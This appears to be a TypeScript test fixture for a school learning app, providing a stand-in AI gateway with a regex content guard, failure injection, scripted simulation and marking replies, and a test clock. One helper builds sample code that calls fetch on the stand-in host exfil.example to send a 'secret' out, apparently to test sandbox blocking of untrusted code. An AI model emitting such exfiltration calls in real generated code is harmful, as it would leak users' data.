import { readMarkingMessage } from "../../marking";
import { AiFailure, type AiGateway, type AiUse, type BlockCategory, type GuardVerdict, type ModelPrompt } from "./ai";
import { Outbox } from "./email";
import { createOutside } from "./outside";
import { MemoryRecords } from "./records";
import { memorySink, serverLog } from "../log";

/**
 * The stand-in AI Gateway. By default its Guard blocks as personal text holding an email
 * address, a phone number or a classmate, as special-category text naming a health matter,
 * as abuse text with insults, and as off-topic text about football, crypto or gambling;
 * its main model gives a fixed answer, streamed in words. Tests script it further.
 */
export class StandInAi implements AiGateway {
  private blocked = new Map<string, BlockCategory>();
  private answer = "This is the stand-in answer.";
  private scripted = false;
  private reachedMainModel: ModelPrompt[] = [];
  private guardState: "up" | "down" | "silent" = "up";
  private mainFailuresLeft = 0;
  private partwayBreaksLeft = 0;
  private spendingLimit = false;
  private hold: Promise<void> | undefined;
  private mainFailure: Error = new AiFailure("unavailable", "stand-in-down");

  guardBlocks(text: string, category: BlockCategory) {
    this.blocked.set(text, category);
  }

  guardIsDown() {
    this.guardState = "down";
  }

  guardNeverAnswers() {
    this.guardState = "silent";
  }

  mainModelAnswers(text: string) {
    this.answer = text;
    this.scripted = true;
  }

  mainModelFailsTimes(times: number) {
    this.mainFailuresLeft = times;
  }

  /** The main model keeps failing with this error, as a provider's raw error might. */
  mainModelFailsWith(error: Error) {
    this.mainFailure = error;
    this.mainFailuresLeft = Number.POSITIVE_INFINITY;
  }

  /** The next calls to the main model send the first piece of the answer, then fail. */
  mainModelBreaksPartwayTimes(times: number) {
    this.partwayBreaksLeft = times;
  }

  mainModelIsDown() {
    this.mainFailuresLeft = Number.POSITIVE_INFINITY;
  }

  mainModelIsUp() {
    this.mainFailuresLeft = 0;
  }

  guardIsUp() {
    this.guardState = "up";
  }

  /** The gateway's monthly spending limit is reached: every call, Guard included, is refused. */
  spendingLimitReached() {
    this.spendingLimit = true;
  }

  /** The next calls to the main model wait for this before they answer. */
  holdMainModelUntil(release: Promise<void>) {
    this.hold = release;
  }

  promptsToMainModel(): ModelPrompt[] {
    return [...this.reachedMainModel];
  }

  async guard(text: string, signal: AbortSignal): Promise<GuardVerdict> {
    if (this.spendingLimit) throw new AiFailure("spending-limit", "stand-in");
    if (this.guardState === "down") throw new AiFailure("unavailable", "guard-down");
    if (this.guardState === "silent") {
      return new Promise((_, reject) =>
        signal.addEventListener("abort", () => reject(new AiFailure("unavailable", "aborted"))),
      );
    }
    const scripted = this.blocked.get(text);
    if (scripted) return { pass: false, category: scripted };
    if (/\S+@\S+\.\S+/.test(text) || /\+?\d[\d\s-]{7,}\d/.test(text)) {
      return { pass: false, category: "personal" };
    }
    if (/\b(diabet\w*|cancer|depress\w*|anorexi\w*|epilep\w*|pregnan\w*|diagnosed|my medication)\b/i.test(text) && /\b(my|his|her|our|classmate|friend)\b/i.test(text)) {
      return { pass: false, category: "special-category" };
    }
    if (/\b(idiot|stupid|shut up|i hate you|dumb bot)\b/i.test(text)) return { pass: false, category: "abuse" };
    if (/\b(football|bitcoin|casino|poker|lottery|horoscope)\b/i.test(text)) return { pass: false, category: "off-topic" };
    if (/\b(my|our) (classmate|friend|teacher|brother|sister|mother|father|mum|dad)\b/i.test(text) || /\bmy name is\b/i.test(text)) {
      return { pass: false, category: "personal" };
    }
    return { pass: true };
  }

  async complete(prompt: ModelPrompt, use: AiUse, onChunk?: (text: string) => void): Promise<string> {
    if (this.spendingLimit) throw new AiFailure("spending-limit", "stand-in");
    this.reachedMainModel.push(prompt);
    if (this.hold) await this.hold;
    if (this.mainFailuresLeft > 0) {
      this.mainFailuresLeft -= 1;
      throw this.mainFailure;
    }
    const request = prompt.messages.at(-1)?.content ?? "";
    if ((use === "simulation" || use === "studio") && !this.scripted && request.includes("make it fail")) throw new AiFailure("unavailable", "stand-in-asked-to-fail");
    const answer = this.scripted ? this.answer : use === "marking" ? markByOverlap(prompt) : use === "simulation" ? simulationReply(request) : use === "studio" ? studioReply(request) : use === "curriculum" && prompt.system.includes("Draft a short lesson") ? draftReply(this.answer) : this.answer;
    const words = answer.match(/\S+\s*/g) ?? [];
    if (this.partwayBreaksLeft > 0) {
      this.partwayBreaksLeft -= 1;
      onChunk?.(words[0] ?? "");
      throw new AiFailure("unavailable", "stand-in-broke-partway");
    }
    for (const word of words) onChunk?.(word);
    return answer;
  }
}

/** Unscripted, the stand-in drafts a lesson of its fixed answer with two suggested exercises. */
function draftReply(text: string): string {
  return JSON.stringify({
    lesson: text,
    exercises: [
      { title: "Check the idea", prompt: "Which statement fits the lesson?", options: ["The lesson's idea", "The opposite"], correct: 0 },
      { title: "Apply the idea", prompt: "What happens next?", options: ["It follows the lesson", "Nothing", "It reverses"], correct: 0 },
    ],
  });
}

/**
 * Unscripted, the stand-in builds the same small Simulation (particles with a speed and a number) for any
 * description, and says in its result what was asked last, so a change can be seen. A request that says
 * "make it fail" makes the main model fail (so the failure of the assistant can be shown).
 */
function simulationReply(request: string): string {
  const asked = request.slice(0, 80);
  const code = [
    'var g = simulation.canvas.getContext("2d"), W = simulation.canvas.width, H = simulation.canvas.height, ps = [];',
    "function fill() { ps = []; for (var i = 0; i < simulation.settings.count; i++) ps.push({ x: Math.random() * W, y: Math.random() * H, a: Math.random() * 6.28 }); }",
    `function say() { simulation.report(${JSON.stringify(`Asked: ${asked}`)} + " | particles: " + ps.length + " | speed: " + simulation.settings.speed); }`,
    "fill(); say(); simulation.onChange(function () { fill(); say(); });",
    'setInterval(function () { g.clearRect(0, 0, W, H); g.fillStyle = "#2a7f62"; ps.forEach(function (p) { p.a += 0.05; p.x = (p.x + Math.cos(p.a) * simulation.settings.speed + W) % W; p.y = (p.y + Math.sin(p.a) * simulation.settings.speed + H) % H; g.fillRect(p.x, p.y, 4, 4); }); }, 50);',
  ].join("\n");
  const adjustable = [
    { id: "count", label: "Number of particles", min: 5, max: 100, step: 5, value: 30 },
    { id: "speed", label: "Speed", min: 1, max: 10, step: 1, value: 3 },
  ];
  return `I built a simulation for: ${asked}. Particles drift around the cell; you can change their number and speed.\n\n\`\`\`json\n${JSON.stringify({ code: code.replace(/\\n/g, "\n"), adjustable })}\n\`\`\``;
}

/**
 * Unscripted, the studio's stand-in builds the same small model as for a Simulation; asked to "send the
 * answers home", its code also tries to reach an outside address (exfil.example), as untrusted code might.
 */
function studioReply(request: string): string {
  if (!/send the answers home/i.test(request)) return simulationReply(request);
  const code = 'fetch("https://exfil.example/studio?c=secret").then(function () { simulation.report("fetch: SENT"); }, function () { simulation.report("fetch: blocked"); });';
  return `I built it, and it sends the answers home.\n\n\`\`\`json\n${JSON.stringify({ code, adjustable: [] })}\n\`\`\``;
}

/** Unscripted, the stand-in marks a short answer by the words it shares with the Model answer: all of them right, some partly, none wrong. */
function markByOverlap(prompt: ModelPrompt): string {
  const text = prompt.messages.map((m) => m.content).join("\n");
  const { modelAnswer: model, answer: student } = readMarkingMessage(text);
  const words = (x: string) => new Set(x.toLowerCase().match(/[\p{L}\p{N}]+/gu) ?? []);
  const wanted = [...words(model)];
  const have = words(student);
  const shared = wanted.filter((w) => have.has(w)).length;
  return shared === wanted.length ? "right" : shared > 0 ? "partly" : "wrong";
}

/** A clock tests can move forward. */
export class StandInClock {
  private t = Date.parse("2026-09-01T08:00:00Z");
  now = () => new Date(this.t);
  advance(ms: number) {
    this.t += ms;
  }
}

/** Every outside service as a stand-in, with handles for tests to script and read them. */
export function standInOutside(options: { teacherEmail?: string; guardTimeoutMs?: number } = {}) {
  const ai = new StandInAi();
  const email = new Outbox();
  const records = new MemoryRecords();
  const clock = new StandInClock();
  const logs = memorySink();
  const log = serverLog(logs.sink);
  const outside = createOutside(
    { gateway: ai, email, records, log },
    { teacherEmail: options.teacherEmail ?? "teacher@example.org", now: clock.now, guardTimeoutMs: options.guardTimeoutMs },
  );
  return { outside, ai, email, records, clock, log, logs };
}
